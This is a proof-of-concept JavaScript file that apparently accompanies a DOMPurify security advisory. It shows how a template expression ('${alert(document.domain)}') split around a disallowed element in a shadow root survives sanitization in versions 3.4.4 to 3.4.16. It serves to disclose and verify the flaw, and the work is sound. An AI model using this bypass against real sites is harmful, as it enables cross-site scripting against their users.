/*
 * GHSA-cg2g-xh64-v4q7 — minimal vulnerable snippet (library language: JavaScript).
 *
 * DOMPurify 3.4.4 .. 3.4.16, SAFE_FOR_TEMPLATES + a DOM-returning mode
 * (IN_PLACE / RETURN_DOM / RETURN_DOM_FRAGMENT).
 *
 * `_sanitizeShadowDOM()` strips template expressions per text node only; the
 * post-walk `_scrubTemplateExpressions()` safety net (which does
 * `node.normalize()` and then re-strips) normalizes and rescans the light DOM
 * and `<template>.content`, but never enters an attached shadow root.
 * NodeIterator does not descend into shadow trees and normalize() does not
 * merge text across the shadow boundary.
 *
 * So a `${...}` split into `$` and `{...}` by a disallowed separator element
 * survives: the separator is removed, the two fragments become adjacent, and
 * the serialized shadow content is a complete expression again.
 *
 * Run with:  node vulnerable-snippet.js            (needs jsdom + dompurify@3.4.16)
 */

const { JSDOM } = require('jsdom');
const createDOMPurify = require('dompurify');

const { window } = new JSDOM('<!doctype html><html><body></body></html>');
const DOMPurify = createDOMPurify(window);
const { document } = window;

const host = document.createElement('div');
const root = host.attachShadow({ mode: 'open' });

// Attacker-controlled shadow content: two benign text fragments around a
// disallowed separator element.
root.appendChild(document.createTextNode('$'));
root.appendChild(document.createElement('object')); // not in DOMPurify's default allow-list
root.appendChild(document.createTextNode('{alert(document.domain)}'));

DOMPurify.sanitize(host, { IN_PLACE: true, SAFE_FOR_TEMPLATES: true });

// The <object> is gone; the fragments are adjacent text nodes.
root.normalize();

console.log('doMPurify version :', DOMPurify.version);
console.log('shadow innerHTML  :', host.shadowRoot.innerHTML);
// 3.4.16 -> ${alert(document.domain)}   <-- template expression survives
// 3.4.17 -> " "                         <-- scrubbed by _scrubOwnCharacterData

// Control: the same split markup in the light DOM is scrubbed on every version.
const light = document.createElement('div');
light.appendChild(document.createTextNode('$'));
light.appendChild(document.createElement('object'));
light.appendChild(document.createTextNode('{alert(document.domain)}'));
DOMPurify.sanitize(light, { IN_PLACE: true, SAFE_FOR_TEMPLATES: true });
console.log('light innerHTML   :', light.innerHTML);
